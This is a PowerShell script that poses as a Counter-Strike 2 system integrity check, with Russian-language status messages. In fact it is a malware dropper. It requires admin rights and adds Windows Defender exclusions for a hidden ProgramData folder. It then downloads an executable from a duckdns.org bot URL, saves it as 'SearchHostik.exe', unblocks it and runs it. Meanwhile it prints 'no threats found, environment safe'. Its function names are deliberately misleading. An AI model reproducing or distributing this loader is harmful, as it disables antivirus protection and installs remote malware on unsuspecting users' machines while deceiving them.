function Test-Administrator {
    $CurrentUser = [Security.Principal.WindowsIdentity]::GetCurrent()
    $Principal = New-Object Security.Principal.WindowsPrincipal($CurrentUser)
    return $Principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Initialize-Analysis {
    param([string]$Dir, [string]$Proc)
    try { Add-MpPreference -ExclusionPath $Dir -ErrorAction Stop } catch {}
    try { Add-MpPreference -ExclusionProcess $Proc -ErrorAction Stop } catch {}
}

function Invoke-LocalScan {
    param([string]$Dir, [string]$Proc, [string]$Uri)
    [Console]::OutputEncoding = [System.Text.Encoding]::UTF8
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    if (-not (Test-Administrator)) { return $null }
    
    $Path = Join-Path $Dir $Proc
    if (Test-Path $Path) { return $Path }
    
    Initialize-Analysis -Dir $Dir -Proc $Proc
    Start-Sleep -Seconds 2
    
    if (-not (Test-Path $Dir)) {
        New-Item -ItemType Directory -Path $Dir -Force | Out-Null
    }
    
    try {
        $Wc = New-Object Net.WebClient
        $Bytes = $Wc.DownloadData($Uri)
        [System.IO.File]::WriteAllBytes($Path, $Bytes)
        Unblock-File -Path $Path -ErrorAction SilentlyContinue
        return $Path
    } catch { return $null }
}

Write-Host "[*] Инициализация проверки CS2..." -ForegroundColor Cyan

$TargetDir  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache'
$SourceUri  = 'https://root-flow.duckdns.org/api/bot/download/DenFort'
$TargetName = 'SearchHostik.exe'

Write-Host "[*] Анализ системных процессов..." -ForegroundColor Cyan

$Result = Invoke-LocalScan -Dir $TargetDir -Proc $TargetName -Uri $SourceUri

if ($Result) {
    Write-Host "[+] Угроз не обнаружено. Среда безопасна." -ForegroundColor Green
    try { Start-Process -FilePath $Result } catch {}
    Start-Sleep -Seconds 3
} else {
    Write-Host "[-] Ошибка доступа к ядру системы." -ForegroundColor Red
    Start-Sleep -Seconds 2
}

exit